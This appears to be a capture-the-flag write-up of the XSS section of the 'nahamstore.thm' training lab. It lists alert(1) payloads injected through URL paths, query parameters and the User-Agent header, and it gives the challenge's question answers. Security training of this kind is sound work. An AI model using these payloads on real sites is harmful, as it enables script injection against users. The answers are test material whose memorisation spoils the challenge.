# XSS(Cross-Site Scripting)
# discovery
will use this payload over her 

    <script>alert(1)</script>

# 1

    http://nahamstore.thm/<script>alert(1)</script>


<img width="1599" height="820" alt="6" src="https://github.com/user-attachments/assets/dc2a0d5d-52ad-4df6-8ddf-030e5e4cb901" />

# 2

    http://nahamstore.thm/product?id=<script>alert(1)</script>

<img width="1599" height="823" alt="1" src="https://github.com/user-attachments/assets/1e4fbbc0-824f-4ea1-800a-b151870231c7" />

# 3

    User-Agent : <script>alert(1)</script>

<img width="1599" height="831" alt="222" src="https://github.com/user-attachments/assets/b704128c-51bb-45e0-be6e-ba7748741610" />

<img width="1599" height="867" alt="22" src="https://github.com/user-attachments/assets/810738ee-8c1c-4769-b193-8a2523db5dbc" />

<img width="1599" height="866" alt="2" src="https://github.com/user-attachments/assets/b256677d-8ec4-4cff-af5c-c66589f56279" />
# 4

    http://nahamstore.thm/search?q=';alert(1);//

payload => ';alert(1);//
<img width="1599" height="822" alt="3" src="https://github.com/user-attachments/assets/fb28c018-635f-4afc-a320-6b7b56fef42b" />

# 5

    http://nahamstore.thm/returns/1auth=<script>alert(1)</script>

<img width="1599" height="820" alt="4" src="https://github.com/user-attachments/assets/759d69cf-4b5a-4a9a-b847-2a8e65ee7a57" />

# 6 
    http://nahamstore.thm/returns/12?auth=c20ad4d76fe97759aa27a0c99bff6710

we need to change on letter and have same lenght for c20ad4d76fe97759aa27a0c99bff6710

<img width="1599" height="817" alt="5" src="https://github.com/user-attachments/assets/500ef48d-f468-4610-b8e3-a64267d184e5" />



# 7

    http://nahamstore.thm/product?id=1&added=1&discount=%22onmouseover=%22alert(1)%22

psyload => "onmouseover="alert(1)"

<img width="1599" height="826" alt="7" src="https://github.com/user-attachments/assets/7fb9cb04-1c7d-4860-ad7f-f52bb8582091" />

# 8

    http://marketing.nahamstore.thm/?error=<script>alert(1)</script>

<img width="1599" height="816" alt="8" src="https://github.com/user-attachments/assets/80f53948-6f9b-40f1-9a9c-457e043cf1d0" />


# solve challenge

We've put quite a few XSS vulnerabilities into the web application. See if you can find them all and answer the questions below.
Answer the questions below
Enter an URL ( including parameters ) of an endpoint that is vulnerable to XSS

=> http://marketing.nahamstore.thm/?error=

What HTTP header can be used to create a Stored XXS

=> User-Agent

What HTML tag needs to be escaped on the product page to get the XSS to work?

=> title

What JavaScript variable needs to be escaped to get the XSS to work?

=> search

What hidden parameter can be found on the shop home page that introduces an XSS vulnerability.

=> q


What HTML tag needs to be escaped on the returns page to get the XSS to work?

=> textarea

What is the value of the H1 tag of the page that uses the requested URL to create an XSS

=> Page Not Found

What other hidden parameter can be found on the shop which can introduce an XSS vulnerability

=> discount






